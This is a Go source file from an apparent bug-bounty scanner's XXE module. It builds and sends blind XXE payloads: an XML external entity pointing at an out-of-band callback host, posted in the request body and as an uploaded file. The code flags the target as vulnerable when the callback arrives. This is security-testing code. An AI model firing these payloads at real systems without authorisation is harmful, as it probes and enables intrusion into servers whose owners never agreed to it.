package xxe

import (
	"bytes"
	"context"
	"fmt"
	"mime/multipart"
	"net/http"
	"path/filepath"
	"strings"

	"bbtool/internal/modules/apischema"
	"bbtool/internal/oob"
	"bbtool/internal/rawreq"
)

// blindOOBBody is PortSwigger's own documented "detecting blind XXE
// using out-of-band (OOB) techniques" shape: a general entity whose
// SYSTEM identifier points directly at a real, externally-observable
// callback host. Unlike fileReadPayloads above, this never needs its
// resolved content reflected back in the response at all -- a real XML
// parser that resolves external entities makes the outbound HTTP
// request the moment it parses &xxe; into the document, whether or not
// that content ever reaches the client. This is the one technique in
// this package that can catch a genuinely BLIND XXE -- this package's
// own doc comment previously documented that as a gap needing "the same
// real interactsh-protocol client this project's other OOB-requiring
// techniques... don't have built"; that client already exists
// (internal/oob's provider-agnostic Confirmer, already wired into
// ssrf/log4shell/wpxmlrpc), it was simply never retrofitted here.
func blindOOBBody(host string) string {
	return `<?xml version="1.0" encoding="UTF-8"?>` +
		`<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://` + host + `/">]>` +
		`<foo>&xxe;</foo>`
}

// testBlindOOB attempts the OOB confirmation technique above against
// targetURL, trying every contentTypes value this package already uses
// for its content-based payloads within the SAME Confirm call (one
// real-callback wait window covers both attempts, rather than paying
// for a separate OOB round-trip per content type). Only ever attempted
// when confirmer is non-nil -- no OOB provider configured means zero
// behavior change, exactly like ssrf.testBlindOOB/log4shell/wpxmlrpc's
// identical confirmer==nil short-circuit. A negative OOB result is not
// reported at all, for the same reason ssrf.testBlindOOB's own doc
// comment gives: a real negative OOB check is stronger evidence of "not
// vulnerable" than silence, never just a weaker positive.
func testBlindOOB(ctx context.Context, client *http.Client, targetURL string, confirmer oob.Confirmer, onAttempt func(string)) *Finding {
	if confirmer == nil {
		return nil
	}
	var rawReq, usedCT string
	confirmed, detail, err := confirmer.Confirm(ctx, func(host string) error {
		body := blindOOBBody(host)
		for _, ct := range contentTypes {
			if ctx.Err() != nil {
				return ctx.Err()
			}
			if onAttempt != nil {
				onAttempt("trying blind XXE OOB callback (" + ct + ") at " + targetURL)
			}
			req, reqErr := http.NewRequestWithContext(ctx, http.MethodPost, targetURL, strings.NewReader(body))
			if reqErr != nil {
				continue
			}
			req.Header.Set("Content-Type", ct)
			rawReq = rawreq.Capture(req)
			usedCT = ct
			resp, doErr := client.Do(req)
			if doErr != nil {
				continue
			}
			resp.Body.Close()
		}
		return nil
	})
	if err != nil || !confirmed {
		return nil
	}
	return &Finding{
		Title:    "Blind XML External Entity (XXE) injection confirmed via real OOB callback",
		Severity: SeverityCritical, Exploited: true,
		Description: fmt.Sprintf("Posting a real XML body (Content-Type: %s) with a DOCTYPE declaring an external entity whose SYSTEM "+
			"identifier points at an external, attacker-controlled host to %s caused the server to make a real outbound request to it "+
			"-- confirmed via an actual observed interaction, not a timing guess or reflected content. This proves the server's XML "+
			"parser resolves external entities even though no part of the resolved content was ever reflected back to the client (a "+
			"genuinely blind XXE).\n\nReal OOB interaction: %s", usedCT, targetURL, detail),
		Evidence: detail,
		URL:      targetURL, RawRequest: rawReq,
	}
}

// testBlindOOBMultipart is testBlindOOB's TestMultipartUpload
// counterpart -- the same blindOOBBody delivered as the uploaded file's
// own content, alongside every OTHER field from the original captured
// submission resubmitted at its real captured value unchanged (same
// reasoning as TestMultipartUpload's own doc comment).
func testBlindOOBMultipart(ctx context.Context, client *http.Client, targetURL, method string, upload apischema.MultipartUpload, confirmer oob.Confirmer, onAttempt func(string)) *Finding {
	if confirmer == nil {
		return nil
	}
	fileFieldName, originalFilename, otherFields := upload.FileFieldName, upload.OriginalFilename, upload.OtherFields
	candidateNames := []string{"payload.xml"}
	if ext := filepath.Ext(originalFilename); ext != "" && !strings.EqualFold(ext, ".xml") {
		candidateNames = append(candidateNames, "payload"+ext)
	}

	var rawReq, usedName string
	confirmed, detail, err := confirmer.Confirm(ctx, func(host string) error {
		body := blindOOBBody(host)
		for _, filename := range candidateNames {
			if ctx.Err() != nil {
				return ctx.Err()
			}
			var buf bytes.Buffer
			w := multipart.NewWriter(&buf)
			for name, val := range otherFields {
				_ = w.WriteField(name, val)
			}
			fw, err := w.CreateFormFile(fileFieldName, filename)
			if err != nil {
				continue
			}
			_, _ = fw.Write([]byte(body))
			_ = w.Close()

			if onAttempt != nil {
				onAttempt("trying blind XXE-via-file-upload OOB callback (filename " + filename + ") at " + targetURL)
			}
			req, reqErr := http.NewRequestWithContext(ctx, method, targetURL, bytes.NewReader(buf.Bytes()))
			if reqErr != nil {
				continue
			}
			req.Header.Set("Content-Type", w.FormDataContentType())
			rawReq = rawreq.Capture(req)
			usedName = filename
			resp, doErr := client.Do(req)
			if doErr != nil {
				continue
			}
			resp.Body.Close()
		}
		return nil
	})
	if err != nil || !confirmed {
		return nil
	}
	return &Finding{
		Title:    "Blind XML External Entity (XXE) injection confirmed via file upload and real OOB callback",
		Severity: SeverityCritical, Exploited: true,
		Description: fmt.Sprintf("Uploading a file named %q (replacing a real, already-captured form submission's own upload field %q, "+
			"every OTHER field resubmitted at its real captured value unchanged) whose content is a DOCTYPE declaring an external "+
			"entity whose SYSTEM identifier points at an external, attacker-controlled host to %s caused the server to make a real "+
			"outbound request to it -- confirmed via an actual observed interaction, not reflected content. This proves the server "+
			"parses the uploaded file as XML with external entity resolution enabled, even though no part of the resolved content "+
			"ever reached the client (a genuinely blind XXE).\n\nReal OOB interaction: %s", usedName, fileFieldName, targetURL, detail),
		Evidence: detail,
		URL:      targetURL, RawRequest: rawReq,
	}
}
